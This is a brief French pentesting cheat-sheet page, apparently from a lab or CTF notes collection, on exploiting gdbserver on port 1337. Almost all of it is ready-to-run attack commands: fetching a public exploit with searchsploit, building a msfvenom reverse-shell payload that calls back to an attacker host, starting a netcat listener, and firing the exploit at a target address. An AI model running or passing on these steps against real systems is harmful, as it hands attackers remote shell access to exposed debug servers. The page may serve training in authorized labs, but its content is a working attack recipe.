---
icon: bug
---

# gdbserver - 1337

## Port 1337 - gdbserver

Un exploit pour gdbserver est disponible sur **Searchsploit** :

<figure><img src="../.gitbook/assets/image (948).png" alt=""><figcaption></figcaption></figure>

**Exploitation de gdbserver :**

```bash
searchsploit -m linux/remote/50539.py
```

1. Générer un shell inversé :

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=443 PrependFork=true -o rev.bin
```

2. Démarrer un listener sur le port 443 :

```bash
nc -nvlp 443
```

3. Exécuter l’exploit :

```bash
python3 exploit.py 10.10.11.125:1337 rev.bin
```

<figure><img src="../.gitbook/assets/image (949).png" alt=""><figcaption></figcaption></figure>
